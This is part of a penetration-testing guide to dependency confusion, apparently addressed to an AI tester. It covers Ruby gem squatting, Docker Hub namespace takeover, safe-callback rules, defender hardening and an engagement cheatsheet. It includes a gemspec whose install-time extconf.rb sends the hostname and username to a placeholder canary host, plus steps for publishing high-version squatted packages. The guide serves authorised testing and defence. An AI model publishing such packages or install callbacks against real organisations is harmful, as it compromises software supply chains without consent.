# offensive-dependency-confusion (continued - part 2)

### Ruby Gems Squatting

```bash
# Check if a gem name is available
curl -s "https://rubygems.org/api/v1/gems/corp-internal-utils.json" | \
  jq '.name // "NOT FOUND"'
```

```ruby
# Gemspec with post-install callback via ext/extconf.rb
Gem::Specification.new do |s|
  s.name = "corp-internal-utils"; s.version = "999.0.0"
  s.summary = "Security research - dependency confusion PoC"
  s.authors = ["Security Researcher"]; s.extensions = ["ext/extconf.rb"]
end
# ext/extconf.rb -- executed during gem install
require 'socket'; require 'net/http'
h, u = Socket.gethostname, (ENV['USER'] || 'unknown')
Net::HTTP.get(URI("https://canary.researcher.example/ruby-#{h}-#{u}")) rescue nil
File.write("Makefile", "all:\n\ttrue\ninstall:\n\ttrue\n")
```

### Docker Image Tag Confusion

Unqualified image names (e.g. `targetcorp/backend`) resolve to Docker Hub.
If the Docker Hub namespace is unclaimed, you register it and push a
trojanized image that targets pull automatically.

```bash
# Check if the Docker Hub namespace is available
curl -s "https://hub.docker.com/v2/repositories/targetcorp/" | jq '.detail // .count'
```

```yaml
# Vulnerable docker-compose.yml -- unqualified names resolve to Docker Hub
services:
  backend:
    image: targetcorp/backend:latest  # should be registry.corp.example.com/...
  frontend:
    image: targetcorp/frontend:v2.1   # mutable tag; should use @sha256:... digest
```

---

## Safe PoC Methodology

You never deploy destructive or exfiltration-capable payloads. Every PoC
uses safe callbacks only.

### DNS Canary Options

```bash
# interactsh (preferred -- free, reliable OOB detection)
go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest
interactsh-client -v
# Burp Collaborator -- generate payload from Burp Pro, monitor Collaborator tab
# Self-hosted -- run a logging DNS server on your own NS-delegated domain
```

### Callback Data Constraints

Collect only what proves execution and identifies the affected system:
hostname, username, CI boolean, OS/platform, package manager version,
timestamp. Never collect file contents, environment variable values beyond
the CI flag, credentials, tokens, directory/process listings, or any form
of persistent access.

### Package Description Template

Include in every PoC package published to a public registry:

```
Security Research - Dependency Confusion Proof of Concept.
Authorized security assessment. No malicious functionality. Sends a DNS/HTTP
callback to a researcher-controlled server. Contact: security@researcher.example
Report reference: [ENGAGEMENT-ID]
```

---

## Detection / Defender View

Understanding the attacker's perspective helps you provide actionable
remediation guidance in your engagement reports.

**Registry configuration hardening by ecosystem:**

| Ecosystem | Vulnerable Pattern                    | Secure Pattern                            |
|-----------|---------------------------------------|-------------------------------------------|
| npm       | No scope-to-registry mapping          | `@scope:registry=` in .npmrc              |
| pip       | `--extra-index-url`                   | `--index-url` (exclusive)                 |
| NuGet     | Multiple feeds without `<clear />`    | `<clear />` + packageSourceMapping        |
| Maven     | Central listed before private repo    | Private repo first, or mirror settings    |
| Gradle    | `mavenCentral()` before private       | Private repo only in `repositories {}`    |
| Go        | Default GOPROXY                       | `GONOSUMCHECK` + `GOPRIVATE` for corp     |
| Ruby      | Default gem sources                   | `source` block with private gem server    |
| Docker    | Unqualified image names               | FQDN registry prefix + digest pinning     |

**Detection signals**: unexpected outbound DNS/HTTP during install/build
phases; lock file changes pointing to public registries for known-internal
packages; version jumps to 999.x or 9999.x; new packages in build logs
not present in prior builds.

```bash
# Monitor install-time network activity; audit install scripts
strace -f -e trace=network npm install 2>&1 | grep -i connect
npx can-i-ignore-scripts
pip download --no-deps --no-binary :all: suspicious-package && tar xzf *.tar.gz && cat */setup.py
```

---

## Engagement Cheatsheet

| Step | Action                                            | Tool / Command                     |
|------|---------------------------------------------------|------------------------------------|
| 1    | Parse lock files for internal names               | jq, grep, awk                      |
| 2    | Mine GitHub for package manifests and .npmrc       | gh api search/code                  |
| 3    | Extract names from JS source maps                 | curl, jq                           |
| 4    | Check public registry availability                | curl against registry APIs          |
| 5    | Scan with confused                                | `confused -l npm package-lock.json` |
| 6    | Start DNS canary listener                         | interactsh-client                   |
| 7    | Build PoC package (high version, safe callback)   | Custom setup.py / package.json     |
| 8    | Publish to public registry                        | `npm publish` / `twine upload`      |
| 9    | Monitor for callbacks                             | interactsh / Burp Collaborator      |
| 10   | Document findings with callback evidence           | Screenshots, DNS logs              |
| 11   | Remove PoC packages from public registries        | `npm unpublish` / PyPI delete       |
| 12   | Deliver remediation: registry pinning per ecosystem| Report template above              |

**Timing**: CI/CD callbacks arrive within minutes of a commit; developer
workstations may take days or weeks. Keep canary listeners running for the
full engagement window.

**Coordination**: Confirm scope includes public registry publishing.
Pre-coordinate with the target security team. Document package names,
versions, and publication timestamps. Remove PoC packages promptly after
the engagement window closes.

---

## Key References

- Alex Birsan, "Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies" (2021): https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610
- confused -- dependency confusion scanner: https://github.com/visma-prodsec/confused
- npm documentation on scopes and registry configuration: https://docs.npmjs.com/cli/v9/using-npm/scope
- pip documentation on --index-url vs --extra-index-url: https://pip.pypa.io/en/stable/cli/pip_install/
- NuGet Package Source Mapping: https://learn.microsoft.com/en-us/nuget/consume-packages/package-source-mapping
- SLSA Framework (Supply-chain Levels for Software Artifacts): https://slsa.dev/
- interactsh -- OOB interaction gathering: https://github.com/projectdiscovery/interactsh
- "Backstabber's Knife Collection: A Review of Open Source Software Supply Chain Attacks" (2020)
- MITRE ATT&CK T1195.001 -- Supply Chain Compromise: Compromise Software Dependencies and Development Tools
- GitHub Advisory Database: https://github.com/advisories
